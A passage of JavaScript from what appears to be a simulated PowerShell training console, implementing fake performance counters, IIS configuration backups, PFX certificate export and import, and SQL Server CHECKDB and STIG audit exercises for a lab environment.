  var W5_NAMES = { 'processor': 'Processor', 'memory': 'Memory', 'system': 'System', 'logicaldisk': 'LogicalDisk', 'web service': 'Web Service', 'w3svc_w3wp': 'W3SVC_W3WP', 'http service request queues': 'HTTP Service Request Queues', 'asp.net': 'ASP.NET', 'asp.net applications': 'ASP.NET Applications', 'sqlserver:general statistics': 'SQLServer:General Statistics', 'sqlserver:sql statistics': 'SQLServer:SQL Statistics', 'sqlserver:buffer manager': 'SQLServer:Buffer Manager' };
  function w5Instances(session, h, set) {
    var st = session.iis(h);
    if (set === 'web service') return ['_Total'].concat(st ? st.sites.map(function (s) { return s.Name; }) : []);
    if (set === 'w3svc_w3wp') return ['_Total'].concat(st ? st.pools.filter(function (p) { return p.State === 'Started'; }).map(function (p, i) { return (4412 + i * 236) + '_' + p.Name; }) : []);
    if (set === 'http service request queues') return st ? st.pools.map(function (p) { return p.Name; }) : [];
    return (W5_SETS[set].inst || null);
  }
  function w5Value(session, h, set, inst, counter, k) {
    var load = session.w5Loading(h), sqlLoad = session.w5Loading('LAB-WEB01') || session.w5Loading('LAB-WEB02'), j = function (v, pct) { return Math.max(0, Math.round(v * (1 + (Math.sin(k * 2.3 + v) * (pct || 0.06))) * 100) / 100); };
    var c = counter.toLowerCase(), pool = /labapppool$/i.test(inst || ''), stopped = false, st = session.iis(h);
    if (st && set === 'http service request queues') { var pp = findPool(st, inst); stopped = pp && pp.State !== 'Started'; }
    var tot = /^_total$|^__total__$/i.test(inst || '');
    switch (set) {
      case 'processor': return c === '% processor time' ? j(h === 'LAB-SQL01' ? (sqlLoad ? 14 : 6) : load ? 11.5 : 4.2, 0.15) : c === '% privileged time' ? j(load ? 3.1 : 1.2) : c === '% user time' ? j(load ? 8.4 : 3) : j(load ? 2400 : 1100);
      case 'memory': return c === 'available mbytes' ? j(h === 'LAB-SQL01' ? 1890 : load ? 9420 : 9850, 0.01) : c === 'pages/sec' ? j(load ? 3 : 1.5, 0.3) : c === 'committed bytes' ? j(h === 'LAB-SQL01' ? 14.2e9 : 5.9e9, 0.01) : j(h === 'LAB-SQL01' ? 86 : 37, 0.02);
      case 'system': return c === 'processor queue length' ? (load ? 1 : 0) : c === 'context switches/sec' ? j(load ? 6400 : 2100) : 412000 + k;
      case 'logicaldisk': return c === '% free space' ? (inst === 'D:' ? 22 : inst === 'C:' ? 58.6 : 40.3) : c === 'free megabytes' ? (inst === 'D:' ? 45056 : 59710) : c === 'current disk queue length' ? 0 : j(0.004, 0.2);
      case 'web service': if (/^default web site$/i.test(inst)) return 0; return c === 'current connections' ? Math.round(j(load ? 46 : 3, 0.1)) : c === 'total method requests/sec' || c === 'get requests/sec' ? j(load ? 7.9 : 1.8, 0.1) : c === 'bytes sent/sec' ? j(load ? 52000 : 9000) : 1803400 + k;
      case 'w3svc_w3wp': if (!tot && !pool) return 0; return c === 'active requests' ? Math.round(j(load ? 24 : 0, 0.1)) : c === 'requests / sec' ? j(load ? 7.4 : 1.7, 0.1) : c === 'active threads count' ? Math.round(j(load ? 31 : 4, 0.05)) : 48210 + k * 3;
      case 'http service request queues': if (!pool) return 0; return c === 'rejectedrequests' ? (stopped ? 214 + k * 3 : 0) : c === 'arrivalrate' ? j(stopped ? 1.2 : load ? 7.9 : 1.8) : 0;
      case 'asp.net': return c === 'requests queued' ? Math.round(j(load ? 18 : 0, 0.15)) : c === 'requests current' ? Math.round(j(load ? 42 : 1, 0.1)) : c === 'request execution time' ? Math.round(j(load ? 9350 : 42, 0.08)) : c === 'request wait time' ? Math.round(j(load ? 2800 : 0, 0.1)) : 0;
      case 'asp.net applications': return c === 'requests/sec' ? j(load ? 7.4 : 1.6, 0.1) : c === 'requests executing' ? Math.round(j(load ? 24 : 0, 0.1)) : c === 'requests in application queue' ? Math.round(j(load ? 18 : 0, 0.15)) : 0;
      case 'sqlserver:general statistics': return c === 'user connections' ? Math.round(j(sqlLoad ? 64 : 38, 0.05)) : c === 'processes blocked' ? (sqlLoad ? Math.round(j(22, 0.1)) : 0) : j(0.4, 0.3);
      case 'sqlserver:sql statistics': return c === 'batch requests/sec' ? j(sqlLoad ? 41 : 85, 0.1) : j(sqlLoad ? 3 : 6, 0.2);
      case 'sqlserver:buffer manager': return c === 'page life expectancy' ? Math.round(j(4210, 0.01)) : 99.9;
    }
    return 0;
  }
  function w5Paths(session, h, spec) {
    var mm = /^(?:\\\\([\w.-]+))?\\([^\\(]+?)(?:\(([^)]*)\))?\\(.+)$/.exec(spec.trim());
    if (!mm) throw new PSError('Get-Counter : The specified counter path could not be interpreted.');
    var host = (mm[1] || h).toUpperCase().split('.')[0], set = mm[2].toLowerCase(), info = W5_SETS[set];
    if (!labHost(host)) throw new PSError('Get-Counter : Unable to connect to the specified computer or the computer is offline.');
    if (!info || (info.web && host === 'LAB-SQL01') || (info.sql && host !== 'LAB-SQL01')) throw new PSError('Get-Counter : The specified object was not found on the computer.' + (info ? (info.web ? ' (' + host + ' has no IIS.)' : ' (SQL Server counters are on LAB-SQL01.)') : ''));
    var all = w5Instances(session, host, set), insts;
    if (all) {
      if (mm[3] === undefined) throw new PSError('Get-Counter : The specified instance is not present. (' + W5_NAMES[set] + ' has instances: add one, like (' + all[0] + '), or (*) for all.)');
      var re = wildToRe(mm[3]); insts = all.filter(function (x) { return re.test(x); });
      if (!insts.length) throw new PSError('Get-Counter : The specified instance is not present.');
    } else insts = [null];
    var cre = wildToRe(mm[4]), cs = info.c.filter(function (x) { return cre.test(x); });
    if (!cs.length) throw new PSError('Get-Counter : The specified counter could not be found.');
    var out = [];
    insts.forEach(function (i) { cs.forEach(function (c) { out.push({ host: host, set: set, inst: i, counter: c, path: ('\\\\' + host + '\\' + W5_NAMES[set] + (i !== null ? '(' + i + ')' : '') + '\\' + c).toLowerCase() }); }); });
    return out;
  }
  DEFAULT_PROPS.PerformanceCounterSampleSet = ['Timestamp', { label: 'CounterSamples', get: function (o) { return o.CounterSamples.map(function (s) { return s.Path + ' : ' + s.CookedValue; }).join('   '); } }];
  DEFAULT_PROPS.PerformanceCounterSample = ['Path', 'InstanceName', 'CookedValue'];
  DEFAULT_PROPS.CounterSet = ['CounterSetName', 'MachineName', 'CounterSetType', 'Description', { label: 'Paths', get: function (o) { return '{' + o.Paths.slice(0, 2).join(', ') + (o.Paths.length > 2 ? '...' : '') + '}'; } }];
  def('Get-Counter', 'Reads Windows performance counters (CPU, memory, IIS, ASP.NET, SQL Server) from this computer or others.', function (b) {
    var self = this, here = curHost(this);
    if (b.sw('Continuous')) throw new PSError('Get-Counter -Continuous runs until you press Ctrl+C. In the practice console, use -SampleInterval and -MaxSamples instead.', 'unsupported');
    var hosts = b.has('ComputerName') ? toArr(b.get('ComputerName')).map(function (x) { return toStr(x).toUpperCase().split('.')[0]; }) : [here];
    if (b.has('ListSet')) {
      var want = toArr(b.get('ListSet')).map(function (x) { return wildToRe(toStr(x)); }), out = [];
      hosts.forEach(function (hh) {
        if (!labHost(hh)) throw new PSError('Get-Counter : Unable to connect to the specified computer or the computer is offline.');
        Object.keys(W5_SETS).forEach(function (k) {
          var info = W5_SETS[k]; if ((info.web && hh === 'LAB-SQL01') || (info.sql && hh !== 'LAB-SQL01')) return;
          if (!want.some(function (r) { return r.test(W5_NAMES[k]); })) return;
          var inst = w5Instances(self, hh, k);
          out.push({ __type: 'CounterSet', CounterSetName: W5_NAMES[k], MachineName: hh === here ? '.' : hh, CounterSetType: inst ? 'MultiInstance' : 'SingleInstance', Description: info.d,
            Paths: info.c.map(function (c) { return '\\' + W5_NAMES[k] + (inst ? '(*)' : '') + '\\' + c; }), PathsWithInstances: inst ? [].concat.apply([], inst.map(function (i) { return info.c.map(function (c) { return '\\' + W5_NAMES[k] + '(' + i + ')\\' + c; }); })) : [] });
        });
      });
      if (!out.length) throw new PSError('Get-Counter : Cannot find any performance counter sets on the ' + hosts.join(', ') + ' computers that match the following: ' + toArr(b.get('ListSet')).join(', ') + '.');
      return out;
    }
    var specs = b.has('Counter') ? toArr(b.get('Counter')) : b.pos.length ? toArr(b.get('', 0)) : ['\\network interface(*)\\bytes total/sec', '\\processor(_total)\\% processor time', '\\memory\\% committed bytes in use', '\\memory\\cache faults/sec', '\\physicaldisk(_total)\\% disk time', '\\physicaldisk(_total)\\current disk queue length'];
    if (!b.has('Counter') && !b.pos.length) specs = ['\\processor(_total)\\% processor time', '\\memory\\% committed bytes in use'];
    var paths = [];
    hosts.forEach(function (hh) { specs.forEach(function (sp) { var t = toStr(sp); if (b.has('ComputerName') && /^\\\\/.test(t)) t = t.replace(/^\\\\[^\\]+/, ''); paths = paths.concat(w5Paths(self, hh, t)); }); });
    var interval = b.has('SampleInterval') ? Number(b.get('SampleInterval')) : 1, max = b.has('MaxSamples') ? Number(b.get('MaxSamples')) : 1, sets = [];
    for (var k = 0; k < max; k++) {
      if (k > 0) { this.simCost(interval * 1000); x4Refresh(this); }
      var ts = new Date(Date.now() + k * interval * 1000);
      var samples = paths.map(function (p) { var v = w5Value(self, p.host, p.set, p.inst, p.counter, k); return { __type: 'PerformanceCounterSample', Path: p.path, InstanceName: p.inst === null ? '' : p.inst.toLowerCase(), CookedValue: v, RawValue: Math.round(v), Timestamp: ts, CounterType: 'NumberOfItems32' }; });
      sets.push({ __type: 'PerformanceCounterSampleSet', Timestamp: ts, CounterSamples: samples, Readings: samples.map(function (s) { return s.Path + ' :\r\n' + s.CookedValue; }).join('\r\n\r\n') });
    }
    this.simCost(interval * 1000); x4Refresh(this);
    return sets;
  });

  // ---- Configuration backups ----
  function w5Clone(o) { return JSON.parse(JSON.stringify(o)); }
  var W5_CFG = ['applicationHost.config', 'administration.config', 'redirection.config'];
  Session.prototype.w5Baks = function (h) { this._w5bak = this._w5bak || {}; this._w5bak[h] = this._w5bak[h] || {}; return this._w5bak[h]; };
  DEFAULT_PROPS.WebConfigurationBackup = ['Name', 'CreationDate'];
  def('Backup-WebConfiguration', 'Saves a copy of IIS\'s configuration (applicationHost.config and friends) under a name, so you can restore it.', function (b) {
    var self = this, n = toStr(b.get('Name', 0));
    if (!n) throw new PSError('Backup-WebConfiguration needs -Name, like: Backup-WebConfiguration -Name before-change-1234');
    var h = curHost(this), st = iisOf(this, 'Backup-WebConfiguration'), root = w5Root(h), folder = root + '\\Windows\\System32\\inetsrv\\backup\\' + n;
    if (this.fs[folder.toLowerCase()]) throw new PSError('Backup-WebConfiguration : Cannot create a file when that file already exists. (A backup called "' + n + '" exists: pick another name.)');
    w5Dir(this, folder);
    var files = {};
    W5_CFG.forEach(function (f) {
      var src = self.fs[(root + '\\Windows\\System32\\inetsrv\\config\\' + f).toLowerCase()], text = src ? src.content : '<?xml version="1.0" encoding="UTF-8"?>\r\n<configuration>\r\n</configuration>\r\n';
      files[f] = text; self.writeFile(folder + '\\' + f, text);
    });
    this.writeFile(folder + '\\MBSchema.xml', '<!-- IIS 6 metabase compatibility schema (not used by this lab). -->\r\n');
    this.writeFile(folder + '\\MetaBase.xml', '<!-- IIS 6 metabase compatibility (not used by this lab). -->\r\n');
    var when = new Date();
    this.w5Baks(h)[n.toLowerCase()] = { name: n, when: when, iis: w5Clone(st), files: files };
    return { __type: 'WebConfigurationBackup', Name: n, CreationDate: when, PSComputerName: h };
  });
  def('Get-WebConfigurationBackup', 'Lists the IIS configuration backups on this server.', function (b) {
    var self = this, h = curHost(this), root = w5Root(h); iisOf(this, 'Get-WebConfigurationBackup');
    var folder = (root + '\\Windows\\System32\\inetsrv\\backup\\').toLowerCase(), baks = this.w5Baks(h), want = b.has('Name') || b.pos.length ? wildToRe(toStr(b.get('Name', 0))) : null;
    return Object.keys(this.fs).filter(function (k) { return k.indexOf(folder) === 0 && k.substr(folder.length).indexOf('\\') < 0 && self.fs[k].type === 'dir'; })
      .map(function (k) { var nm = self.fs[k].path.split('\\').pop(), bk = baks[nm.toLowerCase()]; return { __type: 'WebConfigurationBackup', Name: nm, CreationDate: bk ? bk.when : self.fs[k].mtime }; })
      .filter(function (o) { return !want || want.test(o.Name); }).sort(function (a, c) { return a.CreationDate - c.CreationDate; });
  });
  def('Restore-WebConfiguration', 'Puts back an IIS configuration backup made with Backup-WebConfiguration. Every site and pool on the server goes back to that moment.', function (b) {
    var self = this, n = toStr(b.get('Name', 0)), h = curHost(this); iisOf(this, 'Restore-WebConfiguration');
    if (!n) throw new PSError('Restore-WebConfiguration needs -Name, like: Restore-WebConfiguration -Name before-change-1234');
    var root = w5Root(h), folder = root + '\\Windows\\System32\\inetsrv\\backup\\' + n;
    if (!this.fs[folder.toLowerCase()]) throw new PSError("Restore-WebConfiguration : Backup '" + n + "' does not exist. (Get-WebConfigurationBackup lists the backups on " + h + '.)');
    if (b.sw('WhatIf')) { this.emitText('What if: Performing the operation "Restore-WebConfiguration" on target "' + n + '".'); return []; }
    W5_CFG.forEach(function (f) { var src = self.fs[(folder + '\\' + f).toLowerCase()]; if (src) self.writeFile(root + '\\Windows\\System32\\inetsrv\\config\\' + f, src.content); });
    var bk = this.w5Baks(h)[n.toLowerCase()];
    if (bk) this._iis[h] = w5Clone(bk.iis);
    return [];
  });
  // Exporting a certificate with its key, and importing it on another server.
  def('Export-PfxCertificate', 'Exports a certificate and its private key to a password-protected .pfx file.', function (b) {
    var c = b.get('Cert', 0), fp = toStr(b.get('FilePath') || ''), pw = b.get('Password'), self = this;
    if (typeof c === 'string' || (c && c.__type === undefined && toStr(c))) { var th = toStr(c).split('\\').pop().toUpperCase(); c = this.certs.filter(function (x) { return x.Thumbprint === th; })[0]; if (!c) throw new PSError("Export-PfxCertificate : Cannot find path '" + toStr(b.get('Cert', 0)) + "' because it does not exist."); }
    if (!c || c.__type !== 'Cert') throw new PSError('Export-PfxCertificate needs -Cert (a certificate, or its Cert:\\ path) and -FilePath, with -Password as a SecureString.');
    if (!fp) throw new PSError('Export-PfxCertificate needs -FilePath, like: -FilePath C:\\Lab\\Certs\\lab-web01.pfx');
    if (!pw || pw.__type !== 'SecureString') throw new PSError('Export-PfxCertificate : Cannot export a private key without a password. Give -Password as a SecureString (from Get-Secret, or Read-Host -AsSecureString).');
    if (!c.HasPrivateKey) throw new PSError('Export-PfxCertificate : Cannot export non-exportable private key.');
    this._w5pfx = this._w5pfx || {}; var id = 'pfx' + Object.keys(this._w5pfx).length;
    this._w5pfx[id] = { cert: w5Clone(c), pw: pw.__plain };
    ['NotBefore', 'NotAfter'].forEach(function (k) { if (c[k]) self._w5pfx[id].cert[k] = new Date(c[k]); });
    this.writeFile(fp, '[binary certificate file: ' + c.Subject + ', thumbprint ' + c.Thumbprint + ', with its private key, protected by a password] {' + id + '}');
    var n = this.node(fp); if (n) n.size = 3418;
    return this.runSub("Get-Item -Path '" + fp.replace(/'/g, "''") + "'");
  });
  var _impPfxW5 = COMMANDS['import-pfxcertificate'].impl;
  COMMANDS['import-pfxcertificate'].impl = function (b, input, ctx) {
    var n = this.node(toStr(b.get('FilePath', 0))), m = n && /\{(pfx\d+)\}$/.exec(n.content || ''), meta = m && this._w5pfx && this._w5pfx[m[1]];
    if (!meta) return _impPfxW5.call(this, b, input, ctx);
    var store = toStr(b.get('CertStoreLocation') || ''), pw = b.get('Password');
    if (!/^cert:\\localmachine\\my$/i.test(store.replace(/\\$/, ''))) throw new PSError('Import-PfxCertificate : For a web server certificate, use -CertStoreLocation Cert:\\LocalMachine\\My');
    if (!pw || pw.__type !== 'SecureString' || pw.__plain !== meta.pw) throw new PSError('Import-PfxCertificate : The PFX file you are trying to import requires either a different password or membership in an Active Directory principal to which it is protected.' + (pw && pw.__type !== 'SecureString' ? ' (-Password wants a SecureString.)' : ''));
    var c = w5Clone(meta.cert); c.NotBefore = new Date(meta.cert.NotBefore); c.NotAfter = new Date(meta.cert.NotAfter);
    var list = this.certs; if (!list.some(function (x) { return x.Thumbprint === c.Thumbprint; })) list.push(c);
    return c;
  };
  // [version] casts: Major, Minor, Build and Revision, compared part by part.
  var _castW5 = Session.prototype.cast;
  Session.prototype.cast = function (type, v) {
    if (/^(system\.)?version$/i.test(type)) { var vv = verOf(v); if (!vv) throw new PSError('Cannot convert value "' + toStr(v) + '" to type "System.Version". Error: "Version string portion was too short or too long."'); return vv; }
    return _castW5.call(this, type, v);
  };
  // Test-Path on IIS:\AppPools\<name> and IIS:\Sites\<name>.
  x4Wrap('test-path', function (orig, b, input, ctx) {
    var p = toStr(b.get('Path', 0) || b.get('LiteralPath') || ''), m = /^iis:\\(apppools|sites)(?:\\([^\\]+))?\\?$/i.exec(p.replace(/\//g, '\\'));
    if (!m) return orig.call(this, b, input, ctx);
    var st = this.iis(curHost(this)); if (!st) return false;
    if (!m[2]) return true;
    return /^apppools$/i.test(m[1]) ? !!findPool(st, m[2]) : !!findSite(st, m[2]);
  });
  // Data files (.psd1): a hashtable of settings, read without running any code.
  def('Import-PowerShellDataFile', 'Reads a .psd1 data file (a hashtable of settings) without running any commands in it.', function (b) {
    var p = toStr(b.get('Path', 0) || b.get('LiteralPath')), n = this.node(p);
    if (!n || n.type !== 'file') throw new PSError("Import-PowerShellDataFile : Cannot find path '" + this.resolvePath(p) + "' because it does not exist.");
    var body = n.content.replace(/<#[^]*?#>/g, '').split(/\r?\n/).filter(function (l) { return !/^\s*#/.test(l); }).join('\n').trim();
    if (!/^@\{[^]*\}$/.test(body)) throw new PSError("Import-PowerShellDataFile : The file '" + p + "' is not a data file: it must hold one hashtable, @{ ... }.");
    if (/\$(?!true\b|false\b|null\b)\w|\b[A-Za-z]+-[A-Za-z]+\b\s/i.test(body.replace(/'[^']*'|"[^"]*"/g, "''"))) throw new PSError("Import-PowerShellDataFile : Cannot generate a PowerShell object for a ScriptBlock evaluating dynamic expressions. (A .psd1 holds only values: strings, numbers, arrays, hashtables, $true, $false and $null.)");
    return this.runSub(body)[0];
  });
  // =====================================================================
  //  SQL Server troubleshooting, Days 11 to 15: CHECKDB and a damaged
  //  index in LabArchive, a second instance (LAB-SQL01\TOOLS, SQL 2019)
  //  for patching and health checks, STIG settings, and the capstone.
  // =====================================================================
  var _sqlDbsW5 = Session.prototype.sqlDbs;
  Session.prototype.sqlDbs = function () {
    var d = _sqlDbsW5.call(this);
    if (!this._w5arch) { this._w5arch = true; if (!d.some(function (x) { return /^labarchive$/i.test(x[0]); })) d.push(['LabArchive', 'ONLINE', 'SIMPLE']); }
    return d;
  };
  Session.prototype.sql5 = function () {
    if (this._sql5) return this._sql5;
    var cfg = function (cmd) { return { 'show advanced options': [cmd, cmd, 0, 1, 0], 'xp_cmdshell': [cmd, cmd, 0, 1, 1], 'clr enabled': [0, 0, 0, 1, 0], 'clr strict security': [1, 1, 0, 1, 1], 'ole automation procedures': [0, 0, 0, 1, 1], 'remote admin connections': [0, 0, 0, 1, 0],
      'database mail xps': [0, 0, 0, 1, 1], 'cross db ownership chaining': [0, 0, 0, 1, 0], 'ad hoc distributed queries': [0, 0, 0, 1, 1], 'contained database authentication': [0, 0, 0, 1, 0], 'default trace enabled': [1, 1, 0, 1, 1], 'remote access': [1, 1, 0, 1, 0], 'common criteria compliance enabled': [0, 0, 0, 1, 1] }; };
    var t = new Date(Date.now() - 2 * 3600000 - 14 * 60000);
    this._sql5 = {
      archFixed: false, ixDisabled: false, copied: false,
      suspect: [{ database_id: 7, file_id: 1, page_id: 4520, event_type: 1, error_count: 3, last_update_date: t }],
      cfg: { def: cfg(1), tools: cfg(0) },
      audits: { def: [], tools: [{ name: 'STIG_Audit', type: 'FILE', path: 'E:\\SQLAudit\\', onFailure: 'SHUTDOWN SERVER INSTANCE', on: true, spec: { name: 'STIG_Audit_Spec', on: true, groups: ['SUCCESSFUL_LOGIN_GROUP', 'FAILED_LOGIN_GROUP', 'LOGOUT_GROUP', 'SERVER_ROLE_MEMBER_CHANGE_GROUP', 'SERVER_PERMISSION_CHANGE_GROUP', 'DATABASE_PERMISSION_CHANGE_GROUP', 'AUDIT_CHANGE_GROUP'] } }] },
      guest: { labapp: true }, toolsSaOff: false, firstError: t
    };
    return this._sql5;
  };
  var W5_ARCH_OBJ = 1977058079, W5_TOOLS_VER = 'Microsoft SQL Server 2019 (RTM-CU22) (KB5027702) - 15.0.4322.2 (X64) Jul 27 2023 18:11:00 Copyright (C) 2019 Microsoft Corporation Standard Edition (64-bit) on Windows Server 2022 Standard 10.0 <X64> (Build 20348: ) (Hypervisor)';
  function w5Proj(q, rows) {
    var m = /^select\s+(?:top\s*\(?\d+\)?\s+)?(.+?)\s+from\s/i.exec(q); if (!m || /\*|\(/.test(m[1])) return rows;
    var cols = m[1].split(',').map(function (c) { var a = /(?:^|\.)\[?(\w+)\]?(?:\s+as\s+\[?(\w+)\]?)?\s*$/i.exec(c.trim()); return a ? { src: a[1], as: a[2] || a[1] } : null; });
    if (cols.some(function (c) { return !c; })) return rows;
    return toArr(rows).map(function (r) {
      var keys = Object.keys(r), o = {}, ok = true;
      cols.forEach(function (c) { var k = keys.filter(function (x) { return x.toLowerCase() === c.src.toLowerCase(); })[0]; if (k === undefined) ok = false; else o[c.as] = r[k]; });
      return ok ? row(o) : r;
    });
  }
  function w5CheckdbRows(dbn, bad) {
    var r = function (err, lvl, st, msg, rep, extra) { var o = { Error: err, Level: lvl, State: st, MessageText: msg, RepairLevel: rep || null, Status: 16, DbId: bad ? 7 : 5, DbFragId: 1, ObjectId: 0, IndexId: 0, PartitionId: 0, AllocUnitId: 0, RidDbId: 0, RidPruId: 0, File: 0, Page: 0, Slot: 0 }; for (var k in extra || {}) o[k] = extra[k]; return row(o); };
    if (!bad) return [r(8989, 10, 1, "CHECKDB found 0 allocation errors and 0 consistency errors in database '" + dbn + "'.")];
    var where = { ObjectId: W5_ARCH_OBJ, IndexId: 2, PartitionId: 72057594049724416, AllocUnitId: 72057594055622656, File: 1, Page: 4520 };
    return [r(8939, 16, 98, 'Table error: Object ID ' + W5_ARCH_OBJ + ', index ID 2, partition ID 72057594049724416, alloc unit ID 72057594055622656 (type In-row data), page (1:4520). Test (IS_OFF (BUF_IOERR, pBUF->bstat)) failed. Values are 2057 and -4.', 'repair_rebuild', where),
      r(8928, 16, 1, 'Object ID ' + W5_ARCH_OBJ + ', index ID 2, partition ID 72057594049724416, alloc unit ID 72057594055622656 (type In-row data): Page (1:4520) could not be processed.  See other errors for details.', 'repair_rebuild', where),
      r(8990, 10, 1, "CHECKDB found 0 allocation errors and 2 consistency errors in table 'InvoiceLines' (object ID " + W5_ARCH_OBJ + ').', null, { ObjectId: W5_ARCH_OBJ }),
      r(8989, 16, 1, "CHECKDB found 0 allocation errors and 2 consistency errors in database 'LabArchive'."),
      r(8958, 10, 1, 'repair_rebuild is the minimum repair level for the errors found by DBCC CHECKDB (LabArchive).')];
  }
  function w5Configs(set) { return Object.keys(set).map(function (k) { return { name: k, value: set[k][0], value_in_use: set[k][1], minimum: set[k][2], maximum: set[k][3], is_advanced: set[k][4] === 1 }; }); }
  function w5Filter(q, rows) {
    var inm = /\bname\s+in\s*\(([^)]*)\)/i.exec(q), eq = /\bname\s*=\s*n?'([^']+)'/i.exec(q), like = /\bname\s+like\s+n?'([^']+)'/i.exec(q);
    if (inm) { var names = (inm[1].match(/'[^']*'/g) || []).map(function (x) { return x.slice(1, -1).toLowerCase(); }); rows = rows.filter(function (r) { return names.indexOf(r.name.toLowerCase()) >= 0; }); }
    if (eq) rows = rows.filter(function (r) { return r.name.toLowerCase() === eq[1].toLowerCase(); });
    if (like) { var re = new RegExp('^' + like[1].replace(/[.+^${}()|[\]\\]/g, '\\$&').replace(/%/g, '.*').replace(/_/g, '.') + '$', 'i'); rows = rows.filter(function (r) { return re.test(r.name); }); }
    return rows;
  }
  // One statement about settings, audits or guest access. Returns undefined when it isn't one.
  Session.prototype.w5SqlStmt = function (s, inst, db, say) {
    var st = this.sql5(), set = st.cfg[inst], self = this, sl = s.toLowerCase();
    var sp = /^exec(?:ute)?\s+(?:sys\.)?sp_configure(?:\s+n?'([^']+)'(?:\s*,\s*(\d+))?)?\s*$/i.exec(s);
    if (sp) {
      var adv = set['show advanced options'][1] === 1;
      if (!sp[1]) return w5Configs(set).filter(function (c) { return adv || !c.is_advanced; }).map(function (c) { return row({ name: c.name, minimum: c.minimum, maximum: c.maximum, config_value: c.value, run_value: c.value_in_use }); });
      var key = Object.keys(set).filter(function (k) { return k === sp[1].toLowerCase() || (k.indexOf(sp[1].toLowerCase()) === 0); });
      if (key.length !== 1 || (set[key[0]][4] === 1 && !adv)) throw new PSError("Invoke-Sqlcmd : The configuration option '" + sp[1] + "' does not exist, or it may be an advanced option.");
      var c = set[key[0]];
      if (sp[2] === undefined) return row({ name: key[0], minimum: c[2], maximum: c[3], config_value: c[0], run_value: c[1] });
      var nv = Number(sp[2]); if (nv < c[2] || nv > c[3]) throw new PSError('Invoke-Sqlcmd : Valid configuration option values are ' + c[2] + ' to ' + c[3] + '.');
      say("Configuration option '" + key[0] + "' changed from " + c[0] + ' to ' + nv + '. Run the RECONFIGURE statement to install.'); c[0] = nv; return [];
    }
    if (/^reconfigure(\s+with\s+override)?$/i.test(s)) { Object.keys(set).forEach(function (k) { set[k][1] = set[k][0]; }); return []; }
    if (/from\s+(master\.)?sys\.configurations/i.test(s)) {
      var rows = w5Filter(s, w5Configs(set));
      return w5Proj(s, rows.map(function (c) { return row({ name: c.name, value: c.value, value_in_use: c.value_in_use, is_advanced: c.is_advanced }); }));
    }
    var cas = /^create\s+server\s+audit\s+\[?([\w-]+)\]?\s+to\s+(file|application_log|security_log)\b(.*)$/i.exec(s);
    if (cas) {
      if (st.audits[inst].some(function (a) { return a.name.toLowerCase() === cas[1].toLowerCase(); })) throw new PSError("Invoke-Sqlcmd : The server audit '" + cas[1] + "' already exists. Choose a different audit name.");
      var fp = /filepath\s*=\s*n?'([^']+)'/i.exec(cas[3]), of = /on_failure\s*=\s*(continue|shutdown|fail_operation)/i.exec(cas[3]);
      if (/^file$/i.test(cas[2]) && !fp) throw new PSError('Invoke-Sqlcmd : An audit to a file needs FILEPATH, like: TO FILE (FILEPATH = \'D:\\SQLAudit\\\')');
      st.audits[inst].push({ name: cas[1], type: cas[2].toUpperCase(), path: fp ? fp[1] : null, onFailure: of ? { continue: 'CONTINUE', shutdown: 'SHUTDOWN SERVER INSTANCE', fail_operation: 'FAIL OPERATION' }[of[1].toLowerCase()] : 'CONTINUE', on: false, spec: null });
      return [];
    }
    var findAudit = function (n) { var a = st.audits[inst].filter(function (x) { return x.name.toLowerCase() === n.toLowerCase(); })[0]; if (!a) throw new PSError("Invoke-Sqlcmd : Cannot find the audit '" + n + "', because it does not exist or you do not have permission."); return a; };
    var aas = /^alter\s+server\s+audit\s+\[?([\w-]+)\]?\s+with\s*\(\s*state\s*=\s*(on|off)\s*\)$/i.exec(s);
    if (aas) {
      var a = findAudit(aas[1]);
      if (/on/i.test(aas[2]) && a.type === 'FILE') {
        var folder = a.path.replace(/\\+$/, ''), there = withHost(self, 'LAB-SQL01', function () { return self.node(folder); });
        if (!there) throw new PSError("Invoke-Sqlcmd : SQL Server Audit could not write to file '" + a.path + "'. Operating system error 3(The system cannot find the path specified.). (Create the folder on LAB-SQL01 first; the SQL Server service account needs to write there.)");
      }
      a.on = /on/i.test(aas[2]); return [];
    }
    var cspec = /^create\s+server\s+audit\s+specification\s+\[?([\w-]+)\]?\s+for\s+server\s+audit\s+\[?([\w-]+)\]?(.*)$/i.exec(s);
    if (cspec) {
      var au = findAudit(cspec[2]); if (au.spec) throw new PSError("Invoke-Sqlcmd : The audit '" + au.name + "' already has a server audit specification.");
      var groups = []; (cspec[3].match(/add\s*\(\s*(\w+)\s*\)/gi) || []).forEach(function (g) { groups.push(/\(\s*(\w+)/.exec(g)[1].toUpperCase()); });
      if (!groups.length) throw new PSError('Invoke-Sqlcmd : A server audit specification needs at least one ADD (action group).');
      au.spec = { name: cspec[1], on: /state\s*=\s*on/i.test(cspec[3]), groups: groups }; return [];
    }
    var aspec = /^alter\s+server\s+audit\s+specification\s+\[?([\w-]+)\]?\s+with\s*\(\s*state\s*=\s*(on|off)\s*\)$/i.exec(s);
    if (aspec) { var sa = st.audits[inst].filter(function (x) { return x.spec && x.spec.name.toLowerCase() === aspec[1].toLowerCase(); })[0]; if (!sa) throw new PSError("Invoke-Sqlcmd : Cannot find the audit specification '" + aspec[1] + "', because it does not exist or you do not have permission."); sa.spec.on = /on/i.test(aspec[2]); return []; }
    if (/sys\.dm_server_audit_status/i.test(s)) return w5Proj(s, st.audits[inst].map(function (x) { return row({ name: x.name, status_desc: x.on ? 'STARTED' : 'STOPPED', audit_file_path: x.type === 'FILE' ? x.path + x.name + '_0_' + Date.now() + '.sqlaudit' : null }); }));
    if (/sys\.server_audit_specification_details/i.test(s)) { var out = []; st.audits[inst].forEach(function (x) { if (x.spec) x.spec.groups.forEach(function (g) { out.push(row({ SpecificationName: x.spec.name, audit_action_name: g, audited_result: 'SUCCESS AND FAILURE' })); }); }); return out; }
    if (/sys\.server_audit_specifications/i.test(s)) return st.audits[inst].filter(function (x) { return x.spec; }).map(function (x) { return row({ name: x.spec.name, AuditName: x.name, is_state_enabled: x.spec.on }); });
    if (/sys\.server_audits/i.test(s)) return w5Proj(s, st.audits[inst].map(function (x) { return row({ name: x.name, type_desc: x.type, on_failure_desc: x.onFailure, is_state_enabled: x.on }); }));
    if (/sys\.database_permissions/i.test(s) && /guest/i.test(s)) {
      var has = /^(master|tempdb|msdb)$/i.test(db) || (inst === 'def' && /^labapp$/i.test(db) && st.guest.labapp);
      if (!has) return [];
      var o = {}; if (/db_name\(\)/i.test(s)) o[(/db_name\(\)\s+as\s+\[?(\w+)/i.exec(s) || [])[1] || 'Column1'] = db; o.permission_name = 'CONNECT'; o.state_desc = 'GRANT'; o.grantee = 'guest';
      return [row(o)];
    }
